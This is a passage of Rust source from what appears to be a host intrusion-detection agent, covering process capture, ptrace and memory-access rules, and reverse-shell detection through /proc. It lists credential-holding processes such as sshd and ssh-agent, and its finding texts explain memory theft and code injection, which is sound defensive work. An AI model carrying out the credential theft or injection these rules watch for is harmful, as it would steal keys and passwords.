    (!forked_only(&stat)).then_some(pipe)
}

/// A shell is reported twice where there are two sources, and neither always
/// comes in time to read it. Keep one report, the better one. `judged`: those
/// of earlier passes.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) fn one_report_each<'a>(
    execs: Vec<Captured>,
    judged: impl IntoIterator<Item = &'a Captured>,
) -> Vec<Captured> {
    let read = |c: &Captured| c.p.shell.as_ref().is_some_and(|s| s.ended_after.is_empty());
    // One of them may have come before a library was loaded.
    let env = |c: &Captured| c.p.shell.as_ref().map_or(0, |s| s.env.len());
    let argv = |c: &Captured| c.p.shell.as_ref().map(|s| (s.name.clone(), s.argv.clone()));
    let better = |c: &Captured, k: &Captured| read(c) && (!read(k) || env(c) > env(k));
    let same = |a: &Captured, b: &Captured| {
        (a.p.pid, a.p.start) == (b.p.pid, b.p.start) && a.opened != b.opened
    };
    let mut keep: Vec<Captured> = judged
        .into_iter()
        .filter(|j| execs.iter().any(|c| same(c, j)))
        .cloned()
        .collect();
    let old = keep.len();
    // What of `keep` was already the second report of something.
    let mut paired = vec![false; old];
    for c in execs {
        if !is_shell(&norm_name(&c.p.name)) || c.p.start == 0 {
            keep.push(c);
            paired.push(true);
            continue;
        }
        // The other source's report of this start: equal if both were read
        // (a process can start one shell after the other).
        let other = (0..keep.len()).find(|&i| {
            !paired[i]
                && same(&keep[i], &c)
                && (!read(&keep[i]) || !read(&c) || argv(&keep[i]) == argv(&c))
        });
        match other {
            // Judged without knowing the command or its libraries, and now
            // they are known: it counts again.
            Some(i) if i < old && !better(&c, &keep[i]) => paired[i] = true,
            Some(i) if i >= old => {
                paired[i] = true;
                let (program, socket) = (c.program.clone(), c.socket.clone());
                let pipe = keep[i].pipe.or(c.pipe);
                if better(&c, &keep[i]) {
                    let first = std::mem::replace(&mut keep[i], c);
                    keep[i].program = program.or(first.program);
                    keep[i].socket = socket.or(first.socket);
                } else {
                    keep[i].program = keep[i].program.take().or(program);
                    keep[i].socket = keep[i].socket.take().or(socket);
                }
                keep[i].pipe = pipe;
            }
            _ => {
                keep.push(c);
                paired.push(false);
            }
        }
    }
    keep.split_off(old)
}

/// The process rules for a captured start.
pub fn evaluate_captured(c: &Captured, cfg: &Config) -> Vec<Finding> {
    let anc: Vec<&ProcInfo> = c.ancestors.iter().collect();
    evaluate_by(&c.p, &anc, &c.started_by, cfg)
}

/// Why something that a service did is not high.
pub(super) const NOT_OF_SYSTEM: &str = " Nothing shows that the system started this service, and not somebody with an account on this host, so this is rated medium.";

/// The process rules for a start that only Windows' own record tells of: it
/// had ended before the agent looked. `of_system`: did the system start this
/// service?
pub(super) fn evaluate_ended(
    c: &Captured,
    cfg: &Config,
    of_system: &dyn Fn(&ProcInfo) -> bool,
) -> Vec<Finding> {
    let above: Vec<&ProcInfo> = c.ancestors.iter().collect();
    let mut found = evaluate_by(&c.p, &above, &[StartedBy::System; 3], cfg);
    // Installers and updates run from temp folders all day and end at once.
    found.retain(|f| f.rule != "proc.suspicious_path");
    // Whoever tries a web server on their own desktop is no reason to cut the
    // host off.
    for f in found.iter_mut().filter(|f| f.rule == "proc.service_shell") {
        let pid = f.evidence.get("service_pid").cloned().unwrap_or_default();
        let service = above.iter().find(|a| a.pid.to_string() == pid);
        if f.evidence.contains_key("doubt") {
            f.severity = Severity::Medium;
            f.detail = f.detail.replace("rated high, not critical", "rated medium");
        } else if !service.is_some_and(|s| of_system(s)) {
            f.severity = Severity::Medium;
            f.detail.push_str(NOT_OF_SYSTEM);
        }
    }
    found
}

/// Capture a process that has just started a new program. Done at once,
/// from the event thread: a short-lived program is gone a moment later.
#[cfg(target_os = "linux")]
pub fn capture(pid: u32, users: &HashMap<u32, String>, me: u32) -> Option<Captured> {
    // A shell first: it can be another program within a millisecond.
    let stat = crate::util::read_lossy(format!("/proc/{}/stat", pid));
    let mut shell = ProcInfo {
        pid,
        ..Default::default()
    };
    let mut pipe = None;
    let mut held = None;
    if let Some((name, ppid, start)) = stat.as_deref().and_then(parse_stat) {
        // `base64 -d` on a few bytes is gone just as soon.
        if let Some(fd) = pipe_fd(&norm_name(&name)) {
            pipe = pipe_at(pid, fd);
        }
        if ppid != me && is_shell(&norm_name(&name)) {
            (shell.name, shell.ppid, shell.start) = (name, ppid, start);
            // (Anything can call itself a shell, and be gone before its
            // command is read.)
            held = memory::running(pid, None).filter(memory::Running::in_memory);
            await_exec(&mut shell, &Until::Now);
        }
    }
    // The program next: on a fast machine a short-lived one has exited, and
    // its /proc entry lost the path, within a millisecond.
    let first = memory::running(pid, held.as_ref());
    // Gone already: what is known of it is filled in from the file it
    // executed (kevents, fanotify) before it is judged.
    let nothing = || {
        let p = ProcInfo {
            pid,
            ..Default::default()
        };
        (p, None)
    };
    let (mut p, mut running) = read_proc_only(pid, users, first.as_ref()).unwrap_or_else(nothing);
    let mut seen_as = None;
    if shell.start != 0 {
        // Whatever it is by now, a shell is what started.
        if p.start != shell.start || norm_name(&p.name) != norm_name(&shell.name) {
            running = None;
            p.cmdline = String::new();
        }
        (p.name, p.ppid, p.start) = (shell.name, shell.ppid, shell.start);
        if let Some(s) = shell
            .shell
            .as_ref()
            .filter(|s| is_shell(&norm_name(&s.name)))
        {
            running = memory::Running::called(&s.exe, [running, first, held]);
            seen_as = Some(s.exe.clone());
        } else if running.is_none() {
            running = held;
        }
        if !shell.cmdline.is_empty() {
            p.cmdline = shell.cmdline;
        }
        p.shell = shell.shell;
    } else {
        running = match running {
            Some(r) => Some(r.or_held(first)),
            None => first,
        };
    }
    if p.ppid == me {
        return None;
    }
    let mut ancestors = Vec::new();
    let mut cur = p.ppid;
    for _ in 0..3 {
        if cur == 0 || cur == pid {
            break;
        }
        let Some(a) = read_proc(cur, users) else {
            break;
        };
        cur = a.ppid;
        ancestors.push(a);
    }
    let socket = top_socket_shell(&p, &ancestors);
    let program = program(&p);
    // Last: it can take a moment.
    let (exe, memory) = match (running, seen_as) {
        (Some(r), _) => r.judge_start(p.ppid),
        (None, Some(exe)) => {
            let start = memory::Start::of(&exe);
            (exe, start)
        }
        (None, None) => Default::default(),
    };
    p.exe = match exe.is_empty() {
        true => super::kevents::exec_path(pid).unwrap_or_default(),
        false => exe,
    };
    Some(Captured {
        opened: false,
        program,
        p,
        started_by: Vec::new(),
        ancestors,
        socket,
        pipe,
        memory,
    })
}

/// Capture a process as the kernel opens a program file for it to run
/// (fanotify). At this moment /proc still shows the program it is leaving,
/// so the name and path come from the file; the parent, user and start
/// time do not change with exec. `interpreter`: what the file names after
/// "#!", if it is a script. `shells_only`: the connector reports the rest.
#[cfg(target_os = "linux")]
pub fn capture_opened(
    pid: u32,
    path: &str,
    interpreter: Option<String>,
    users: &HashMap<u32, String>,
    me: u32,
    trail: &mut Trail,
    shells_only: bool,
) -> Option<(shells::Opened, Option<Captured>)> {
    let stat = |pid: u32| crate::util::read_lossy(format!("/proc/{}/stat", pid));
    let forked = stat(pid).is_some_and(|s| forked_only(&s));
    let shell = is_shell(&norm_name(basename(path)));
    let before = if shells_only && !shell {
        stat(pid).and_then(|s| parse_stat(&s)).map(|s| ProcInfo {
            pid,
            ppid: s.1,
            start: s.2,
            cmdline: read_cmdline(pid),
            ..Default::default()
        })
    } else {
        read_proc(pid, users)
    };
    if pid == me || before.as_ref().is_some_and(|b| b.ppid == me) {
        return None;
    }
    let (ppid, start, user, old) = before
        .map(|b| (b.ppid, b.start, b.user, (b.exe, b.cmdline)))
        .unwrap_or_default();
    let short = |c: String| Some(c).filter(|c| c.len() <= 1024).unwrap_or_default();
    let mut opened = shells::Opened {
        pid,
        start,
        ppid,
        above: {
            // A shell can have shells in it, each with one inside: go up
            // through all of them.
            let up = if shells::given(&old.1).is_some() {
                16
            } else {
                1
            };
            let parent = |p: &u32| {
                let up = Some(*p).filter(|p| *p > 1).and_then(stat);
                up.and_then(|s| parse_stat(&s)).map(|s| s.1)
            };
            std::iter::successors(parent(&ppid), parent)
                .take(up)
                .collect()
        },
        path: path.to_string(),
        script: interpreter.is_some(),
        from: short(old.1.clone()),
        // Of the service's own children nobody asks.
        parent: match ppid > 1 && trail.has(ppid) {
            true => short(read_cmdline(ppid)),
            false => String::new(),
        },
        env: Vec::new(),
    };
    let script = interpreter.map(|i| (path.to_string(), i));
    let after = trail.has(ppid);
    let earlier = trail.note(pid, start, script);
    if !shell {
        // Started by a shell, or in its place: the service is one above.
        let service = match after {
            true => opened.above.first().copied().unwrap_or(0),
            false if earlier.is_some() => ppid,
            false => 0,
        };
        if service > 1 {
            opened.env = shells::environment_changed(pid, service);
        }
    }
    if shells_only && !shell {
        return Some((opened, None));
    }
    // The descriptors are already in place when exec opens the program.
    let pipe = pipe_fd(&norm_name(basename(path))).and_then(|fd| pipe_at(pid, fd));
    let mut p = ProcInfo {
        pid,
        ppid,
        name: basename(path).chars().take(15).collect(),
        exe: path.to_string(),
        cmdline: String::new(),
        user,
        start,
        shell: None,
    };
    let file = norm_name(basename(path));
    let many = matches!(file.as_str(), "busybox" | "busybox.static" | "toybox");
    if super::extended::listening() && (many || super::extended::is_loader(path)) {
        // What runs is told by the arguments alone: `busybox sh`, or
        // `ld-linux.so.2 /bin/sh`. (Another program of the same file may
        // have been there before.)
        let until = match () {
            _ if forked => Until::Run,
            _ if earlier.is_none() && old.0 == path => Until::Now,
            _ => Until::Changed(old.0, old.1),
        };
        await_exec(&mut p, &until);
        let now = read_proc(pid, users).filter(|n| n.start == start);
        let runs = now.as_ref().map(|n| n.exe.as_str());
        if super::extended::is_loader(path) {
            if runs.is_some_and(|r| !r.is_empty() && r != path) {
                // It was opened for another program after all.
                return Some((opened, None));
            }
        } else if p.cmdline.is_empty() && runs == Some(path) {
            p.cmdline = now.map(|n| n.cmdline).unwrap_or_default();
        }
        if let Some(applet) = super::extended::applet(&p) {
            p.name = applet.chars().take(15).collect();
            if is_shell(&applet) {
                await_exec(&mut p, &Until::Now);
                as_applet(&mut p, &applet);
            }
        }
    } else if shell {
        // Before anything else: some are gone within a millisecond.
        let until = match &earlier {
            _ if forked => Until::Run,
            // It runs something already, and this is the first we heard of
            // it: that is the shell.
            None => Until::Now,
            Some(_) => Until::Changed(old.0, old.1),
        };
        let running = await_exec(&mut p, &until);
        // The kernel opened a script, and then what it names in "#!". Such a
        // process has the name of the script. Not every script opened gets to
        // run, so what the process is called now decides. Gone before that
        // could be seen, it was the script if this is its interpreter.
        if let Some(Some((script, interpreter))) = earlier {
            match running {
                Some(name) => p.name = name,
                None if leads_to(&interpreter).as_deref() == Some(path) => {
                    p.name = basename(&script).chars().take(15).collect();
                }
                None => {}
            }
            if !is_shell(&norm_name(&p.name)) {
                p.shell = None;
            }
        }
    } else if matches!(basename(path), "pkill" | "pgrep" | "killall")
        || super::extended::wants_arguments(path, ppid, &p.user)
    {
        // Whom it kills is in its command line only, and it is gone long
        // before the next pass. (On Debian pkill is a link to pgrep.)
        let until = match forked {
            true => Until::Run,
            // This report came late: it runs already.
            false if old.0 == path => Until::Now,
            false => Until::Changed(old.0, old.1),
        };
        await_exec(&mut p, &until);
    }
    let mut ancestors = Vec::new();
    let mut cur = ppid;
    for _ in 0..3 {
        if cur == 0 || cur == pid {
            break;
        }
        let Some(a) = read_proc(cur, users) else {
            break;
        };
        cur = a.ppid;
        ancestors.push(a);
    }
    let socket = top_socket_shell(&p, &ancestors);
    let c = Captured {
        opened: true,
        program: None,
        p,
        started_by: Vec::new(),
        ancestors,
        socket,
        pipe,
        memory: Default::default(),
    };
    Some((opened, Some(c)))
}

/// `busybox sh -c id` is called busybox by the kernel, and is a shell.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn as_applet(p: &mut ProcInfo, applet: &str) {
    let Some(s) = &mut p.shell else { return };
    let file = |n: &str| matches!(norm_name(basename(n)).as_str(), "busybox" | "toybox");
    if !is_shell(&norm_name(&s.name)) && file(&s.name) {
        s.name = applet.to_string();
        if s.argv.len() > 1 && file(&s.argv[0]) {
            s.argv.remove(0);
        }
    }
}

/// The file a program's name leads to, through any links.
#[cfg(target_os = "linux")]
pub(super) fn leads_to(program: &str) -> Option<String> {
    let real = |p: &str| {
        let p = super::fim::real(p.as_ref()).ok()?;
        Some(p.to_string_lossy().into_owned())
    };
    if program.contains('/') {
        return real(program);
    }
    shells::SYSTEM_BIN
        .iter()
        .find_map(|d| real(&format!("{}/{}", d, program)))
}

#[cfg(target_os = "linux")]
pub(super) fn is_shell_name(name: &str) -> bool {
    is_shell(&norm_name(name))
}

/// Note how a shell was started, while it is still there to be asked.
#[cfg(target_os = "linux")]
pub(super) fn fill_shell(p: &mut ProcInfo) {
    if p.shell.is_none() && p.start != 0 && is_shell(&norm_name(&p.name)) {
        p.shell = shells::read_start(p.pid, p.ppid, p.start).map(Box::new);
    }
}

#[cfg(not(target_os = "linux"))]
fn fill_shell(_p: &mut ProcInfo) {}

/// A script and its interpreter, as named in "#!".
type Script = (String, String);

/// On newer kernels a program on an overlay (any container's) is reported
/// twice as it starts: from there and from the disk below, by the same path.
/// Taken for two, a shell would seem to have started another.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
#[derive(Default)]
pub struct Doubles(std::collections::VecDeque<(u32, u64, String)>);

#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
impl Doubles {
    /// Is this the second report of one start? `dev`: where the file is.
    pub fn second(&mut self, pid: u32, dev: u64, path: &str) -> bool {
        let last = self.0.iter().position(|(p, _, _)| *p == pid);
        let last = last.and_then(|i| self.0.remove(i));
        if last.is_some_and(|(_, d, p)| d != dev && p == path) {
            return true;
        }
        if self.0.len() >= 64 {
            self.0.pop_front();
        }
        self.0.push_back((pid, dev, path.to_string()));
        false
    }
}

/// Processes that opened a program to run lately, with the script if that is
/// what it was: its interpreter is opened next, and is no shell of its own.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
#[derive(Default)]
pub struct Trail(std::collections::VecDeque<(u32, u64, Option<Script>)>);

#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
impl Trail {
    /// Has this process started a program lately?
    #[cfg_attr(not(target_os = "linux"), allow(dead_code))]
    fn has(&self, pid: u32) -> bool {
        self.0.iter().any(|(p, _, _)| *p == pid)
    }

    /// What this process opened before: `None` if nothing is known.
    fn note(&mut self, pid: u32, start: u64, script: Option<Script>) -> Option<Option<Script>> {
        let at = self.0.iter().position(|(p, s, _)| (*p, *s) == (pid, start));
        let earlier = at.and_then(|i| self.0.remove(i)).map(|(_, _, s)| s);
        if self.0.len() >= 256 {
            self.0.pop_front();
        }
        self.0.push_back((pid, start, script));
        earlier
    }
}

/// When a program that was opened to be run is the one running.
#[cfg(target_os = "linux")]
enum Until {
    Now,
    /// The process, only forked so far, runs a program.
    Run,
    /// It runs another than this one (path, command line).
    Changed(String, String),
}

/// Ended, and only waiting for its parent to take note.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn ended(stat: &str) -> bool {
    stat.rsplit_once(')')
        .is_some_and(|(_, rest)| rest.trim_start().starts_with(['Z', 'X']))
}

/// Forked, and still the program of its parent (PF_FORKNOEXEC).
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn forked_only(stat: &str) -> bool {
    stat.rsplit_once(')')
        .and_then(|(_, rest)| rest.split_whitespace().nth(6)?.parse::<u64>().ok())
        .is_some_and(|flags| flags & 0x40 != 0)
}

/// The kernel has opened a shell (or `pkill`) to run it, but /proc still shows
/// the program that asked for it. Wait the moment until the shell is there and
/// read its command: often it is gone, or is another program, long before
/// the next pass. Returns the name of the process once it is there.
#[cfg(target_os = "linux")]
fn await_exec(p: &mut ProcInfo, until: &Until) -> Option<String> {
    let none = HashMap::new();
    let began = std::time::Instant::now();
    let mut running = None;
    loop {
        let stat = crate::util::read_lossy(format!("/proc/{}/stat", p.pid))?;
        let Some((name, _, start)) = parse_stat(&stat).filter(|s| s.2 == p.start) else {
            return running;
        };
        if ended(&stat) {
            return running;
        }
        let there = match until {
            Until::Now => true,
            Until::Run => !forked_only(&stat),
            Until::Changed(exe, cmdline) => read_proc(p.pid, &none)
                .is_some_and(|now| (&now.exe, &now.cmdline) != (exe, cmdline)),
        };
        if there {
            running = Some(name);
            // Between two programs there is nothing to read for a moment.
            if !is_shell(&norm_name(&p.name)) {
                p.cmdline = read_cmdline(p.pid);
                if !p.cmdline.is_empty() {
                    return running;
                }
            }
            fill_shell(p);
            if let Some(s) = &p.shell {
                // What another program shows is not what the shell was given.
                if is_shell(&norm_name(&s.name)) {
                    p.cmdline = if s.argv.is_empty() {
                        read_proc(p.pid, &none)
                            .filter(|now| now.start == start)
                            .map(|now| now.cmdline)
                            .unwrap_or_default()
                    } else {
                        crate::util::clip(s.argv.join(" ").trim(), 4096)
                    };
                }
                running = Some(s.name.clone());
                return running;
            }
        }
        let waited = began.elapsed();
        if waited > std::time::Duration::from_millis(5) {
            return running;
        }
        // Mostly it takes less than a sleep would.
        if waited > std::time::Duration::from_micros(500) {
            std::thread::sleep(std::time::Duration::from_micros(50));
        }
    }
}

pub(super) fn allowed(p: &ProcInfo, cfg: &Config) -> bool {
    let name = norm_name(&p.name);
    cfg.allow.process_names.iter().any(|n| norm_name(n) == name)
        || (!p.exe.is_empty()
            && cfg
                .allow
                .process_paths
                .iter()
                .any(|pre| below(&p.exe, pre, cfg!(windows))))
}

/// Processes holding credentials or running as the system: a tracer
/// attaching to one of them is after keys or passwords, or persistence.
const PTRACE_SENSITIVE: &[&str] = &[
    "sshd",
    "sudo",
    "su",
    "login",
    "passwd",
    "ssh-agent",
    "gpg-agent",
    "gnome-keyring-daemon",
    "polkitd",
    "systemd",
    "init",
];

/// Debuggers and profilers, which attach to their user's own processes.
const DEBUGGERS: &[&str] = &[
    "gdb",
    "gdbserver",
    "strace",
    "ltrace",
    "lldb",
    "lldb-server",
    "py-spy",
    "rbspy",
    "perf",
    "gcore",
    "pstack",
    "eu-stack",
    "valgrind",
    "rr",
    "criu",
];

/// Attaching to another process (ptrace) or reading or writing its memory
/// directly, as audit reported it.
pub fn scan_ptrace(
    cfg: &Config,
    events: &[super::audit::Event],
    parents: &HashMap<u32, u32>,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let mut seen = HashSet::new();
    for e in events {
        let super::audit::Kind::Ptrace { op, write, target } = &e.kind else {
            continue;
        };
        if !seen.insert((e.proc.pid, target.pid, *write)) {
            continue;
        }
        // A target that exited before the event was read: its parent as
        // it started.
        let mut target = target.clone();
        if target.ppid == 0 {
            target.ppid = parents.get(&target.pid).copied().unwrap_or(0);
        }
        if let Some(f) = ptrace_finding(&e.proc, &target, op, *write, cfg) {
            out.push(f);
        }
    }
    out
}

/// Pure, so it is testable.
pub fn ptrace_finding(
    tracer: &ProcInfo,
    target: &ProcInfo,
    op: &str,
    write: bool,
    cfg: &Config,
) -> Option<Finding> {
    if allowed(tracer, cfg) || target.pid == tracer.pid {
        return None;
    }
    // Its own child: debuggers, strace -f, crash handlers.
    if target.ppid == tracer.pid && target.ppid != 0 {
        return None;
    }
    let tname = norm_name(&target.name);
    let sensitive = target.pid == 1 || PTRACE_SENSITIVE.contains(&tname.as_str());
    let same_user = !tracer.user.is_empty() && tracer.user == target.user;
    if DEBUGGERS.contains(&norm_name(&tracer.name).as_str()) && same_user && !sensitive {
        return None;
    }
    let shady = suspicious_path(&tracer.exe).is_some()
        || memory::is(&tracer.exe)
        || tracer.exe.ends_with(" (deleted)");
    let sev = if sensitive || write || shady {
        Severity::High
    } else {
        Severity::Medium
    };
    let who = if target.name.is_empty() {
        format!("pid {}", target.pid)
    } else {
        format!("{} (pid {})", target.name, target.pid)
    };
    let title = match op {
        "process_vm_writev" => format!("{} wrote into the memory of {}", tracer.name, who),
        "process_vm_readv" => format!("{} read the memory of {}", tracer.name, who),
        _ => format!("{} attached to {} with ptrace", tracer.name, who),
    };
    let why = if sensitive {
        " It holds credentials or runs the system: reading its memory yields passwords and keys, writing it plants code there."
    } else if write {
        " Writing another process's memory is how code is injected into it."
    } else {
        ""
    };
    Some(
        base("proc.ptrace_attach", sev, title, tracer)
            .key(format!("{}|{}|{}|{}", tracer.pid, tracer.start, target.pid, write))
            .detail(format!(
                "The process '{}' (pid {}, user '{}') used {} on '{}' (pid {}, user '{}'), outside a debugger's ordinary use on its own user's processes.{}",
                tracer.name, tracer.pid, tracer.user, op, target.name, target.pid, target.user, why
            ))
            .ev("operation", op)
            .ev("target_pid", target.pid)
            .ev("target_process", &target.name)
            .ev("target_exe", &target.exe)
            .ev("target_user", &target.user),
    )
}

fn socket_shell(p: &ProcInfo, remote: &str) -> Finding {
    base(
        "proc.socket_shell",
        Severity::Critical,
        format!("Shell connected to {}: {} (pid {})", remote, p.name, p.pid),
        p,
    )
    .detail(format!(
        "The shell '{}' reads its commands from, or writes its output to, a network connection it opened to {}. That is a reverse shell: someone on that machine is typing commands here. Unlike a command-line match, this holds however the shell was started.",
        p.name, remote
    ))
    .ev("remote", remote)
}

/// One row of `/proc/net/tcp` or `tcp6`.
#[derive(Debug, PartialEq)]
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) struct TcpRow {
    pub(super) local: (std::net::IpAddr, u16),
    pub(super) remote: (std::net::IpAddr, u16),
    pub(super) state: u8,
    pub(super) inode: u64,
}

#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn hex_addr(s: &str) -> Option<(std::net::IpAddr, u16)> {
    let (a, p) = s.split_once(':')?;
    let port = u16::from_str_radix(p, 16).ok()?;
    // The kernel prints each 32-bit word in host byte order.
    let word = |i: usize| -> Option<[u8; 4]> {
        Some(
            u32::from_str_radix(a.get(i * 8..i * 8 + 8)?, 16)
                .ok()?
                .to_ne_bytes(),
        )
    };
    let ip = match a.len() {
        8 => std::net::IpAddr::from(word(0)?),
        32 => {
            let mut b = [0u8; 16];
            for i in 0..4 {
                b[i * 4..i * 4 + 4].copy_from_slice(&word(i)?);
            }
            std::net::IpAddr::from(b)
        }
        _ => return None,
    };
    Some((ip, port))
}

#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub(super) fn parse_tcp_table(text: &str) -> Vec<TcpRow> {
    text.lines()
        .skip(1)
        .filter_map(|l| {
            let f: Vec<&str> = l.split_whitespace().collect();
            Some(TcpRow {
                local: hex_addr(f.get(1)?)?,
                remote: hex_addr(f.get(2)?)?,
                state: u8::from_str_radix(f.get(3)?, 16).ok()?,
                inode: f.get(9)?.parse().ok()?,
            })
        })
        .collect()
}

#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn loopback(ip: &std::net::IpAddr) -> bool {
    match ip {
        std::net::IpAddr::V4(v) => v.is_loopback(),
        std::net::IpAddr::V6(v) => {
            v.is_loopback() || v.to_ipv4_mapped().is_some_and(|m| m.is_loopback())
        }
    }
}

/// The remote end of an outgoing connection among these sockets: not one
/// accepted on a port this host listens on (inetd and socket-activated
/// services hand those to their programs), and not to this host itself.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn outbound_remote(rows: &[TcpRow], inodes: &HashSet<u64>) -> Option<String> {
    const LISTEN: u8 = 0x0A;
    let listening: HashSet<u16> = rows
        .iter()
        .filter(|r| r.state == LISTEN)
        .map(|r| r.local.1)
        .collect();
    rows.iter()
        .filter(|r| r.inode != 0 && inodes.contains(&r.inode) && r.state != LISTEN)
        .filter(|r| r.remote.1 != 0 && !loopback(&r.remote.0))
        .find(|r| !listening.contains(&r.local.1))
        .map(|r| {
            let ip = match r.remote.0 {
                std::net::IpAddr::V6(v) => v
                    .to_ipv4_mapped()
                    .map(std::net::IpAddr::V4)
                    .unwrap_or(r.remote.0),
                v4 => v4,
            };
            std::net::SocketAddr::new(ip, r.remote.1).to_string()
        })
}

/// If stdin, stdout or stderr of the process is an outgoing TCP connection,
/// its remote address. Seen in the process's own network namespace, so a
/// shell in a container is judged by the container's connections.
#[cfg(target_os = "linux")]
pub fn outbound_tcp_stdio(pid: u32) -> Option<String> {
    let mut inodes = HashSet::new();
    for fd in 0..3 {
        if let Ok(l) = std::fs::read_link(format!("/proc/{}/fd/{}", pid, fd)) {
            let l = l.to_string_lossy();
            if let Some(i) = l
                .strip_prefix("socket:[")
                .and_then(|r| r.strip_suffix(']'))
                .and_then(|i| i.parse::<u64>().ok())
            {
                inodes.insert(i);
            }
        }
    }
    if inodes.is_empty() {
        return None;
    }
    let mut rows = Vec::new();
    for t in ["tcp", "tcp6"] {
        // Per network namespace since 2.6.25; the host's table before.
        let text = crate::util::read_lossy(format!("/proc/{}/net/{}", pid, t))
            .or_else(|| crate::util::read_lossy(format!("/proc/net/{}", t)));
        if let Some(text) = text {
            rows.extend(parse_tcp_table(&text));
        }
    }
    outbound_remote(&rows, &inodes)
}

/// A process that has this file open right now, if any.
#[cfg(target_os = "linux")]
pub fn holder_of(path: &std::path::Path) -> Option<u32> {
    let me = std::process::id();
    for e in std::fs::read_dir("/proc").ok()?.flatten() {
        let Some(pid) = e.file_name().to_str().and_then(|s| s.parse::<u32>().ok()) else {
            continue;
        };
        if pid == me {
            continue;
        }
        let Ok(fds) = std::fs::read_dir(e.path().join("fd")) else {
            continue;
        };
        for fd in fds.flatten().take(4096) {
            if std::fs::read_link(fd.path()).is_ok_and(|l| l == path) {
                return Some(pid);
            }
        }
    }
    None
}

/// Windows' own limit. (Cut shorter, a command could hide behind white space.)
pub(super) const LONGEST_COMMAND: usize = 32_767;

/// What the kernel answers when asked for a command line.
#[cfg(windows)]
enum Said {
    Line(String),
    /// The process is gone, or may not be asked.
    Nothing,
    /// Before Windows 8.1.
    CannotSay,
}

/// Microsoft does not describe this question. Task managers have asked it for
/// years, and it takes microseconds, where PowerShell takes a second.
#[cfg(windows)]
fn kernel_cmdline(p: &ProcInfo) -> Said {
    use windows_sys::Wdk::System::Threading::{
        NtQueryInformationProcess, ProcessCommandLineInformation,
    };
    use windows_sys::Win32::Foundation::{
        CloseHandle, STATUS_INVALID_INFO_CLASS, STATUS_NOT_IMPLEMENTED,
    };
    use windows_sys::Win32::System::Threading::{OpenProcess, PROCESS_QUERY_LIMITED_INFORMATION};
    let sane = 1..=2 * LONGEST_COMMAND + 64;
    let mut buf: Vec<u64> = Vec::new();
    let mut status = -1;
    // SAFETY: the process is asked for the size first, then given a buffer of
    // the size it is told; the handle is closed.
    unsafe {
        let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, p.pid);
        if h.is_null() {
            return Said::Nothing;
        }
        // Its number may be somebody else's by now.
        if p.start == 0 || created(h) == p.start {
            let mut n = 0;
            let class = ProcessCommandLineInformation;
            status = NtQueryInformationProcess(h, class, std::ptr::null_mut(), 0, &mut n);
            if sane.contains(&(n as usize)) {
                buf = vec![0; n as usize / 8 + 1];
                let size = std::mem::size_of_val(&buf[..]) as u32;
                status = NtQueryInformationProcess(h, class, buf.as_mut_ptr().cast(), size, &mut n);
            }
        }
        CloseHandle(h);
    }
    if buf.is_empty() && matches!(status, STATUS_INVALID_INFO_CLASS | STATUS_NOT_IMPLEMENTED) {
        return Said::CannotSay;
    }
    if status < 0 || buf.is_empty() {
        return Said::Nothing;
    }
    match text_in(&buf) {
        Some(line) => Said::Line(line.trim().to_string()),
        None => Said::Nothing,
    }
}

/// The text of a UNICODE_STRING at the start of this buffer: its length in
/// bytes, and its address, which lies in the same buffer.
#[cfg(any(windows, test))]
fn text_in(buf: &[u64]) -> Option<String> {
    const WORD: usize = std::mem::size_of::<usize>();
    let bytes: Vec<u8> = buf.iter().flat_map(|w| w.to_ne_bytes()).collect();
    let len = u16::from_ne_bytes(bytes.get(..2)?.try_into().ok()?);
    let at = usize::from_ne_bytes(bytes.get(WORD..2 * WORD)?.try_into().ok()?);
    let from = at.checked_sub(buf.as_ptr() as usize)?;
    let text = bytes.get(from..from.checked_add(len.into())?)?;
    let text = text.as_chunks().0.iter().map(|b| u16::from_ne_bytes(*b));
    Some(String::from_utf16_lossy(&text.collect::<Vec<_>>()))
}

/// When a process was created: milliseconds since 1970, or 0.
#[cfg(windows)]
fn created(process: windows_sys::Win32::Foundation::HANDLE) -> u64 {
    use windows_sys::Win32::Foundation::FILETIME;
    let mut t = [FILETIME::default(); 4];
    let [born, ended, kernel, user] = &mut t;
    // SAFETY: four places for four times.
    let ok = unsafe {
        windows_sys::Win32::System::Threading::GetProcessTimes(process, born, ended, kernel, user)
    };
    if ok == 0 {
        return 0;
    }
    // (Counted from 1601, in steps of 100 ns.)
    let steps = u64::from(t[0].dwHighDateTime) << 32 | u64::from(t[0].dwLowDateTime);
    (steps / 10_000).saturating_sub(11_644_473_600_000)
}

/// Asks about a process in a thread of its own. `None`: no answer in time.
///
/// A command line lies in the memory of the process itself, and that can be a
/// file on a server that says nothing. The kernel then waits for it, and would
/// have this agent wait as well. What hangs is not asked again, and where too
/// many do nothing is.
#[cfg_attr(not(windows), allow(dead_code))]
fn in_time<T: Send + 'static>(
    p: &ProcInfo,
    ask: impl FnOnce(&ProcInfo) -> T + Send + 'static,
) -> Option<T> {
    const WAIT: Duration = Duration::from_millis(500);
    const MOST: usize = 32;
    /// Those that have not answered yet.
    static ASKED: Mutex<Vec<(u32, u64)>> = Mutex::new(Vec::new());
    let asked = || ASKED.lock().unwrap_or_else(|e| e.into_inner());
    let id = (p.pid, p.start);
    {
        let mut asked = asked();
        if asked.len() >= MOST || asked.contains(&id) {
            return None;
        }
        asked.push(id);
    }
    let (tx, rx) = std::sync::mpsc::channel();
    let q = p.clone();
    let thread = std::thread::Builder::new().spawn(move || {
        let answer = ask(&q);
        asked().retain(|a| *a != id);
        let _ = tx.send(answer);
    });
    if thread.is_err() {
        asked().retain(|a| *a != id);
        return None;
    }
    let answer = rx.recv_timeout(WAIT).ok();
    if answer.is_none() {
        let others = match asked().len() >= MOST {
            true => ", nor any other before some of these have ended",
            false => "",
        };
